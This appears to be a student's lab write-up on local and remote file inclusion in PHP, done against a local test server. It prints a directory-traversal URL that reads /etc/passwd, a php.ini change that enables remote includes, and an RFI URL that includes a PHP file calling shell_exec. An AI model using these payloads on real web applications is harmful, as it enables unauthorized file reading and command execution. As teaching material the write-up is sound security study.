**A local file inclusion vulnerability allows the attacker to specify a file local to the target server for either display or rendering.  For instance, a poorly constructed web application could allow the attacker to display the underlying source code of a page or an arbitrary file like /etc/passwd.  If the vulnerability allows the attacker to specify a remote source for inclusion, this allows things like a remote web shell to be included.**

**Class Activity**

**LFI**

* First we created a simple index.php file with different pages that had random content of our choise
* We then used python to host an adhoc web server. 

`php -s 127.0.0.1:9000` - This brought us to our index.php file web server

* From here we could display our own machines /etc/passwd by leveraging directory traversal to read files without the proper authorization - aka file inclusion 

`127.0.0.1:9000/index.php?page=../../../../../etc/passwd`

This provided us with our index.php page **BUT** also the outputs of the requested file. Now that we know how many file directories to move to to get to `/etc/` we can also do other commands like this: 

`127.0.0.1:9000/index.php?page=../../../../../etc/os-release`

**RFI**

PHP has clamped down on enabling remote file includes.  Depending on the version and the settings in your php.ini file, this may be a possibility. In this example, we've exposed rfi.html via a python webserver on 8000. 

With the `php -S 127.0.0.1:9000` still runing

We want to start our python webserver on 8000

`python -m http.server 8000`

We then copied php.ini from `/etc/php/8.1cli/php.ini` but made a change: 

![image](https://github.com/user-attachments/assets/f0974d07-7bdb-4ad2-9a82-761689360552)

You have to turn this pictured flag on

Then we want to restart our local php server with php.ini as the following flag set. 

`php -S 127.0.0.1:9000 -C php.ini` 

`-C php.ini` specifies the configuration file to be used by the PHP server. 

Now to expose rfi.html we want to go to our web browser and type the following url: 

`127.0.0.1:9000/index.php?page=http://127.0.0.1:8000/rfi.html`

We can also create a php file that executes a command. So I created a php file called `rfi.php` with the following content: 

`<?php echo shell_exec("whoami"); ?>`

Now if we were to browse to: 

`127.0.0.1:9000/index.php?page=http://127.0.0.1:8000/rfi.php` 

This php file would execute the whoami command







